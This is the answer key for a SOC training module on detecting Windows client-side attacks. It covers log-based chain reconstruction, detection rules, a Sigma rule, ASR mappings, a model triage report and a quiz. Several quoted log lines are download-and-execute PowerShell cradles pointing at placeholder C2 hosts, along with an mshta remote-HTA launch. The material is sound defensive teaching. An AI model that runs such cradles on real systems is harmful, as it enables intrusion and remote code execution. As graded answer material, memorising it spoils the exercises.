# Answers: Windows Client-Side Attacks (detection)

Course: SOC-200, Module 04. Worked solutions for `lab/README.md`. Field names and event IDs refer to the
synthetic logs in `lab/samples/`; on Path B (your VM) the same fields appear in the live Sysmon,
Security and PowerShell/Operational logs. Detection rules R1-R6 are defined in `content.md`.

## The five chains in the sample set (reference map)

Reconstructing `samples/sysmon-clientside.jsonl` by `ProcessGuid`/`ParentProcessGuid`:

| # | Vector | Chain (parent → child → …) | User | MITRE | Rule(s) |
|---|--------|-----------------------------|------|-------|---------|
| A | Office macro | `explorer → WINWORD (Invoice_Oct.docm) → cmd /c powershell -enc → (net 203.0.113.77:443)` | jsmith | T1566.001, T1204.002, T1059.005/.001 | **R1** (cmd) + **R5** (ps) |
| B | Script dropper | `explorer → wscript (order_details.vbs, from Temp\…zip) → powershell -c IEX DownloadString` | mlee | T1204.002, T1059.007/.001 | **R2** (×2) |
| C | HTA | `explorer → mshta http://192.0.2.50/…hta → powershell Start-BitsTransfer` | rpatel | T1204.001, T1218.005, T1105 | **R4** (×2) |
| D | LNK / cradle | `explorer → powershell -w hidden … iex (iwr …)` | kwong | T1204.002, T1059.001 | **R3** |
| E | Delivery context | MOTW streams on `Invoice_Oct.docm` (ZoneId=3, from mail CDN) and `Q4_report.pdf.lnk` (ZoneId=3) | jsmith / kwong | T1566.001 | **R6** (×2) |

Benign noise that must **not** alert: Outlook/Excel opening normally under `explorer`; the scheduled-task
`powershell -File Collect-Inventory.ps1` under `taskeng.exe` (SYSTEM); the VS Code `Get-ChildItem`.

---

## Exercise 1 — Triage the sample set

Run:

```
.\scripts\Watch-ClientSideChains.ps1 -SamplePath .\samples\sysmon-clientside.jsonl
```

It fires **9 detections** across the **five attack chains** above (R1×1, R5×1, R2×2, R4×2, R3×1, R6×2).
Chain A produces two hits (R1 on the `cmd`, R5 on the encoded `powershell`) — that is one incident, two
rules, which is normal and good (defence in depth of signatures).

**Reconstructing by hand** (don't just trust the tool). Example, chain A: start at the network event
(`DestinationIp 203.0.113.77`, `ProcessGuid aaaa0005`) → parent `aaaa0004` (`cmd.exe`) → parent `aaaa0003`
(`WINWORD.EXE`, opening `Invoice_Oct.docm`) → parent `aaaa0001` (`explorer.exe`). The **anomalous edge** is
`WINWORD → cmd`: Word legitimately never spawns a shell.

**The three benign events and why:**
- `OUTLOOK.EXE` / `EXCEL.EXE` children of `explorer.exe` — a user-facing app launched by the shell, with
  no interpreter child. Normal.
- `powershell -File Collect-Inventory.ps1` under `taskeng.exe` — parent is the Task Scheduler engine, not
  an Office app or script host; command line is a signed internal `.ps1` with no cradle indicators.
- `powershell … Get-ChildItem … | Measure-Object` under `Code.exe` (VS Code) — developer activity; parent
  is a dev tool, command line is a read-only enumeration. No cradle, no hidden window.

The lesson: **the binary (`powershell.exe`) is identical in the malicious and benign cases** — only the
*parent* and the *command-line shape* separate them.

---

## Exercise 2 — Office-macro shape

**Path B (if Office allows it).** With `BenignMacro.vba` in a `.docm`, opening + Enable Content spawns
`calc.exe`. Live telemetry:

```
Sysmon EID 1: ParentImage=...\WINWORD.EXE  Image=...\calc.exe  User=<you>  IntegrityLevel=Medium
```

**Expected outcome on patched Office: it is blocked.** A `.docm` carrying MOTW (ZoneId=3) shows the red
*"Microsoft has blocked macros from running because the source is untrusted"* banner with **no Enable
Content button**. That is the *correct defensive behaviour* and is itself the answer — record it. To see
the chain, either (lab-only, your VM) lower Trust Center → Macro Settings, or use the sample chain A.

**Detection.** Rule **R1** — `ParentImage ∈ {WINWORD,EXCEL,POWERPNT,OUTLOOK,MSPUB,MSACCESS}.EXE` AND
`Image ∈ {interpreter/LOLBin set}`. **False-positive rate: near zero.** Legitimate Office essentially
never spawns `cmd`/`powershell`/`wscript`/`mshta`. The only realistic FPs are a few add-ins invoking
`regsvr32`/`rundll32` at install — allowlist those by hash/path. This is why R1 is the module's flagship
signature.

---

## Exercise 3 — LNK + Mark-of-the-Web

```
.\scripts\New-BenignClientSideTelemetry.ps1 -Scenario All
.\scripts\Watch-ClientSideChains.ps1 -Minutes 10
```

**LNK chain (R3).** The generator creates `Benign_<stamp>.lnk` whose target is
`powershell.exe -NoProfile -WindowStyle Hidden -Command Start-Process calc.exe`, then launches it via
`explorer.exe`:

```
Sysmon EID 1: ParentImage=...\explorer.exe  Image=...\powershell.exe
              CommandLine="... -NoProfile -WindowStyle Hidden -Command Start-Process calc.exe"
```

The signal is **not** the edge alone (`explorer → powershell` happens when a user types in a terminal) —
it is the **hidden-window + long machine-generated command line** a human would not type. Real LNK lures
add `-enc`/`iex`/a URL; in the sample set, chain D (`kwong`) is the live-fire shape of this.

**MOTW (R6).** The generator writes `Downloads\lab_lure_<stamp>.txt` with a `Zone.Identifier` stream:

```
Sysmon EID 15: TargetFilename=...\Downloads\lab_lure_...txt:Zone.Identifier
               Contents="[ZoneTransfer] ZoneId=3 HostUrl=https://files.example-share.test/..."
```

**Why correlate.** The LNK chain alone could be a power user; the MOTW alone is just a download. Together
— *a file that came from the internet was opened and immediately spawned a hidden PowerShell* — they form
a delivery→execution narrative with far higher confidence, which is exactly R6's purpose (raise severity
of an R1-R5 hit whose ancestry includes a ZoneId=3 file). In the sample set this ties
`Q4_report.pdf.lnk` (ZoneId=3) to kwong's chain D.

---

## Exercise 4 — Command line vs. intent

**Chain A (`jsmith`).** Command line (Sysmon `aaaa0005` / 4688):

```
powershell -w hidden -nop -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
```

That tells you: hidden window, no profile, execution-policy bypass, **and a base64 blob** — i.e. "someone
is hiding something." It does **not** tell you what. Join on `ProcessId 8440` into
`powershell-4104.jsonl` (`sb-0001`):

```
IEX (New-Object Net.WebClient).DownloadString('https://cdn-sync.example-c2.test/stage2.ps1')
```

Now you have **intent**: a download-and-execute cradle fetching a second stage. (If you base64-decode the
blob manually, `SQBFAFgA...` is UTF-16LE for `IEX (New-Object Net.WebClient)` — the 4104 entry is simply
the full, already-decoded block.)

**Chain B (`mlee`).** 4104 `sb-0002`: `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a')`
— same cradle pattern via the `wscript` dropper.

**The benign 4104 entries.**
- `sb-0005` `Collect-Inventory.ps1`: `Get-CimInstance Win32_Product | Select Name,Version` — a signed
  internal inventory script from `C:\ProgramData\IT\Scripts\`. Read it → harmless → no alert.
- `sb-0006`: `Get-ChildItem … | Measure-Object` — a developer counting files. No network, no `IEX`.

**Lesson.** `-enc` is a *technique* indicator (R5 — worth a look); it is **not** a verdict. AMSI / 4104
give the deobfuscated text, and only reading that text separates a malicious cradle from a base64'd-but-
benign installer. Alerting on `-enc` alone without this step is how SOCs drown in false positives.

---

## Exercise 5 — 4688-only environment

Using `samples/security-4688.jsonl`:

| Chain | 4688 fields that keep the detection | Lost vs. Sysmon |
|-------|--------------------------------------|-----------------|
| A | `ParentProcessName=…WINWORD.EXE`, `NewProcessName=…cmd.exe`, `CommandLine` (if enabled) | `ProcessGuid`, `Hashes`, `OriginalFileName` |
| B | `ParentProcessName=…explorer.exe`, `NewProcessName=…wscript.exe`, `CommandLine` (Temp\…zip\.vbs) | as above |
| C | `ParentProcessName=…explorer.exe`, `NewProcessName=…mshta.exe`, `CommandLine` (http URL) | as above |

**Join strategy without `ProcessGuid`.** Match a child's `ParentProcessName` + its creation **time
window** against a recently-seen `NewProcessName` on the same host/user (`NewProcessId` of the parent ≈
the child's `ProcessId`/`CreatorProcessId`). It is weaker than the GUID join (PID reuse, missing cmdline),
so correlation is time-bounded and host-scoped.

**The benign one.** The `powershell -File Collect-Inventory.ps1` event has `ParentProcessName=taskeng.exe`
and `SubjectUserName=WORKSTATION01$` (machine account, SYSTEM). Parent is the scheduler, not an Office app
or script host — **no R1/R2/R4 match** — and the command line is a signed internal script. Must not alert.

**Headline risk:** if `ProcessCreationIncludeCmdLine_Enabled` is off, you lose the command line entirely —
R2/R3/R4/R5 (which key on arguments) silently degrade to parent-child-only. Verifying that switch is live
(Exercise 1 / `Get-ClientSideTelemetryStatus.ps1`) is itself a detection-engineering control.

---

## Exercise 6 — Write a detection + ASR mapping

Example answer for the **HTA** vector (chain C). Sigma-style:

```yaml
title: mshta.exe executing remote/script content or spawning an interpreter
status: experimental
logsource: { product: windows, category: process_creation }
detection:
  img:
    Image|endswith: '\mshta.exe'
  remote:
    CommandLine|contains: ['http://', 'https://', 'javascript:', 'vbscript:']
  child:        # evaluated as: mshta is the PARENT of an interpreter
    ParentImage|endswith: '\mshta.exe'
    Image|endswith: ['\powershell.exe','\cmd.exe','\wscript.exe','\cscript.exe']
  condition: (img and remote) or child
level: high
falsepositives:
  - Rare legacy line-of-business apps that ship a local .hta  -> allowlist the specific .hta path/hash
  - Admin tooling that wraps mshta                            -> scope out known management hosts/users
```

**Prove it.** `Watch-ClientSideChains.ps1 -SamplePath .\samples\sysmon-clientside.jsonl` already fires
**R4** on both `mshta http://192.0.2.50/…hta` and the `mshta → powershell` child, and stays silent on all
benign events. (The script's R4 block is this rule in PowerShell form; you can extend it with a stricter
path allowlist to demonstrate FP suppression.)

**ASR mapping.** HTA/script delivery is cut by **Block JavaScript or VBScript from launching downloaded
executable content** — GUID `D3E037E1-3EB8-44C8-A917-57927947596D`. In **Audit** mode it emits
**Event 1121/1122** in `Microsoft-Windows-Windows Defender/Operational` (block vs. audit), which is both a
control and a telemetry source. (For chain A, the mapping is *Block Office apps from creating child
processes*, `D4F940AB-401B-4EFC-AADC-AD5F3C50688A`.)

---

## Exercise 7 (capstone) — Triage report

A model report:

**1. Incident table**

| Chain | Vector | MITRE | Rule | Severity | Key FP to rule out |
|-------|--------|-------|------|----------|--------------------|
| A jsmith | Office macro → cmd → ps cradle | T1566.001 / T1204.002 / T1059.005,.001 | R1+R5 | Critical | add-in regsvr32/rundll32 |
| B mlee | VBS dropper → ps cradle | T1204.002 / T1059.007,.001 | R2 | High | legacy admin VBScript |
| C rpatel | HTA remote → BITS download | T1218.005 / T1105 | R4 | High | legacy LOB .hta |
| D kwong | LNK → hidden ps iex(iwr) | T1204.002 / T1059.001 | R3 | High | power-user/dev one-liners |
| E (delivery) | MOTW on A's doc + D's lnk | T1566.001 | R6 | context | user-downloaded legit files |

**2. Decoded intent (from 4104).** A → `DownloadString('https://cdn-sync.example-c2.test/stage2.ps1')`;
B → `DownloadString('http://198.51.100.23/a')`; C → `Start-BitsTransfer … http://192.0.2.50/s.bin`;
D → `iex (iwr 'http://203.0.113.9/p1')`. All four are stage-2 download-and-execute cradles.

**3. Delivery story.** `Invoice_Oct.docm` reached **jsmith** as a mail attachment (MOTW HostUrl =
mail CDN) → chain A. `Q4_report.pdf.lnk` reached **kwong** via a file-share link (MOTW) → chain D. B and C
lack a captured MOTW in this data set (likely delivered inside a container/ISO that stripped the mark — a
finding in itself: recommend container-inspection).

**4. Prioritised mitigations (each tied to the chain it stops).**
- *Block Office child processes* ASR `D4F940AB-…` → kills **A**. (Audit first, 1121/1122.)
- *Block JS/VBS launching downloaded content* ASR `D3E037E1-…` → kills **B**, **C**.
- *Block executable content from email/webmail* ASR `BE9BA2D9-…` + enforce **Block macros from the
  internet** policy → cuts **A/B** at delivery (and is why real Office blocks the Exercise 2 macro).
- Keep **MOTW/Protected View**; add **container-inspection** so ISO/zip delivery (B/C) keeps the mark.
- Parent-child analytics R1-R5 + **PowerShell 4104/AMSI** on every endpoint → catches all four even if a
  payload changes.
- Constrain/remove `mshta.exe`, `wscript.exe`/`cscript.exe` default handlers → removes C and B's runtime.

**5. Benign, not escalated.** Outlook/Excel normal opens; `Collect-Inventory.ps1` under `taskeng.exe`
(SYSTEM, signed internal script); VS Code `Get-ChildItem`. Each lacks the anomalous-parent edge and/or a
cradle command line.

---

## Self-check quiz

1. Why does client-side evidence live in the process tree rather than on the wire? *(Because there is no
   listening service to attack; the user executes the code, so the artefact is which app spawned which
   child — the parent-child chain.)*
2. Which field do you join on to rebuild a chain reliably, and why not PID? *(`ProcessGuid` /
   `ParentProcessGuid`; PIDs are reused and will stitch the wrong tree.)*
3. Give the one-sentence signature most client-side detections reduce to. *(A user-facing application is
   the ancestor of a scripting interpreter or LOLBin.)*
4. `-EncodedCommand` is on the command line. What have you proven, and what must you do next? *(Proven:
   something was hidden — a technique indicator, not a verdict. Next: read the decoded script via 4104 /
   AMSI to determine intent.)*
5. Why is "Office app spawns `cmd`/`powershell`" near-zero false positive? *(Legitimate Office essentially
   never launches a shell; the main exceptions are a few add-ins using regsvr32/rundll32, allowlisted by
   hash.)*
6. What is Mark-of-the-Web, which Sysmon event exposes it, and why do attackers use ISO/zip? *(A
   `Zone.Identifier:ZoneId=3` ADS tagging internet-origin files; Sysmon EID 15; containers historically
   let extracted files lose the mark, bypassing Protected View/macro-blocking.)*
7. Name two ASR GUIDs and the chain each stops. *(`D4F940AB-…` Office child processes → macro chain;
   `D3E037E1-…` JS/VBS launching downloaded content → script-host/HTA chains. Also acceptable:
   `BE9BA2D9-…` email/webmail executable content.)*
8. In a 4688-only shop with command line disabled, which rules degrade and how? *(R2/R3/R4/R5 rely on
   arguments and collapse to parent-child-only; you lose URL/`-enc`/`iex` matching and must lean on the
   anomalous-parent edge plus time-bounded PID correlation.)*
9. Map the HTA chain to MITRE. *(T1204.001 User Execution: Malicious Link / T1218.005 mshta /
   T1105 Ingress Tool Transfer; delivery T1566.)*
10. Why run Exercise 1 (prove telemetry is live) before any detection work? *(4104/AMSI and 4688 command
    line are off by default on many hosts; a rule you cannot feed silently never fires — an unverified
    source is a blind spot.)*
